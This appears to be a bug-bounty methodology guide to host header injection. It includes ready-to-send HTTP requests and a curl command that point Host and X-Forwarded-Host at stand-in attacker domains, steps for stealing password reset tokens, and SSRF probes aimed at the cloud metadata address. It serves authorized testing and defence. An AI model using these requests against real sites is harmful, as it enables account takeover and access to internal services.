# Host Header Injection

## Overview
Host header injection occurs when an application uses the HTTP `Host` header to construct URLs or make decisions without validating it against an allowlist — enabling password reset poisoning, cache poisoning, SSRF, and routing bypasses.

---

## Why It Happens
- Application trusts `Host` header to build absolute URLs (password reset links, canonical URLs)
- Middleware or frameworks use `Host` to determine application routing without validation
- Reverse proxies forward the `Host` header without verification
- Duplicate `Host` headers or `X-Forwarded-Host` trusted without validation

---

## Testing Mindset
- The `Host` header is attacker-controlled if the server accepts arbitrary values
- Password reset poisoning is the highest-impact, most practical exploit
- Also test: cache poisoning, open redirect, SSRF, routing bypass
- Always check `X-Forwarded-Host`, `X-Host`, `X-Original-Host` as alternative injection points

---

## Where To Test
- Password reset flow (token generation)
- Email confirmation / magic link generation
- Canonical URL generation in responses
- Redirect logic that uses the Host to construct the redirect target
- Multi-tenant routing by Host header
- Internal routing decisions (`/admin` only allowed from internal Host)

---

## Testing Methodology

### Step 1 — Baseline Test
Send a normal request and modify the `Host` header:
```http
POST /forgot-password HTTP/1.1
Host: evil.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.com
```
Check: does the password reset email sent to the victim contain `evil.com` in the reset link?

### Step 2 — X-Forwarded-Host Injection
Many apps that correctly validate the `Host` header still trust `X-Forwarded-Host`:
```http
POST /forgot-password HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

email=victim@target.com
```

Other headers to try:
```
X-Host: evil.com
X-Forwarded-Server: evil.com
X-HTTP-Host-Override: evil.com
Forwarded: host=evil.com
```

### Step 3 — Ambiguous Host Injection
Send two `Host` headers — some parsers use the first, others the second:
```http
POST /forgot-password HTTP/1.1
Host: target.com
Host: evil.com

email=victim@target.com
```

### Step 4 — Password Reset Poisoning Full Attack Chain
1. Send the poisoned password reset request (with `Host: evil.com`)
2. Victim receives email containing: `https://evil.com/reset?token=SECRETTOKEN`
3. Victim clicks link → browser navigates to `evil.com`
4. Attacker captures the token from their server logs
5. Attacker uses the token at `https://target.com/reset?token=SECRETTOKEN` to reset the victim's password

### Step 5 — SSRF via Host Header
Some apps use the Host header to make back-end requests:
```http
GET / HTTP/1.1
Host: 169.254.169.254
```
Or:
```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: 169.254.169.254
```

### Step 6 — Cache Poisoning via Host Header
If the Host header is reflected in the response body (e.g., in canonical URLs, resource links) and the response is cached:
```http
GET / HTTP/1.1
Host: evil.com
```
Response includes:
```html
<link rel="canonical" href="https://evil.com/page">
<script src="https://evil.com/static/app.js">
```
If cached → all users receive a response pointing to `evil.com` (open redirect, resource hijacking).

### Step 7 — Routing Bypass
Some load balancers or WAFs route requests based on the Host header:
```http
GET /admin HTTP/1.1
Host: internal.target.com
```
Test: does routing by an unexpected Host value grant access to internal paths?

---

## Practical Test Cases

- `Host: evil.com` on password reset endpoint → check email for poisoned link
- `X-Forwarded-Host: evil.com` on password reset → same check
- `Host: 127.0.0.1` on password reset → SSRF to localhost?
- `Host: target.com:@evil.com` → credential-in-host bypass?
- `Host: target.com.evil.com` → subdomain confusion?
- Double Host: `Host: target.com` + `Host: evil.com` → which is used?
- `Host: evil.com` on home page → canonical URL points to `evil.com` in response? Cached?
- `X-Forwarded-Host: 169.254.169.254` on any endpoint → SSRF?

---

## Burp Suite Testing

- **Repeater**: modify Host header directly (Burp allows this via right-click → Edit Request)
- **Param Miner**: automatically tests Host header variations and `X-*` headers
- **Collaborator**: set Host to your Collaborator URL to detect password reset poisoning (watch for DNS/HTTP interactions)
- **Scanner**: may detect basic host header injection

---

## Automation Ideas

```bash
# Test host header injection with curl
curl -s -X POST https://target.com/forgot-password \
  -H "Host: evil.com" \
  -d "email=your_own_email@test.com"
# Check your inbox — does the reset link say evil.com?

# Nuclei
nuclei -u https://target.com -t vulnerabilities/generic/host-header-injection.yaml
```

---

## Common Developer Mistakes

- Building reset URLs as: `"https://" + request.getHeader("Host") + "/reset?token=" + token`
- Trusting `X-Forwarded-Host` without validation (common in reverse proxy setups)
- Only validating the Host header on some endpoints (e.g., protected routes) but not on unauthenticated ones like password reset

---

## Real Bug Bounty Scenarios

- **Password reset poisoning**: `Host: attacker.com` in POST to `/password/forgot` → victim receives `https://attacker.com/password/reset?token=abc123` → attacker captures token from server access log → resets victim's password
- **X-Forwarded-Host poisoning**: app validates `Host` but trusts `X-Forwarded-Host` which is forwarded by the load balancer — `X-Forwarded-Host: attacker.com` poisons reset emails
- **Cache poisoning via Host**: reflected `Host` in page's JS `src` attribute; cached version serves JS from attacker domain

---

## Chaining Opportunities

- **Host Header + Password Reset → ATO** (primary chain)
- **Host Header + Cache Poisoning → Mass XSS/Redirect**
- **Host Header + SSRF** (via routing to internal services)
- **Host Header + Open Redirect** (reflected Host in Location header)

---

## Reporting Notes

- **Impact**: ATO via password reset poisoning; mass redirect via cache poisoning
- **Evidence**: show the poisoned reset email received; show the token captured at the attacker's domain
- **Note**: use your own email account as the "victim" for testing — never test on real victims' accounts
- **Severity**: P1 for confirmed password reset poisoning leading to ATO; P2 for cache poisoning
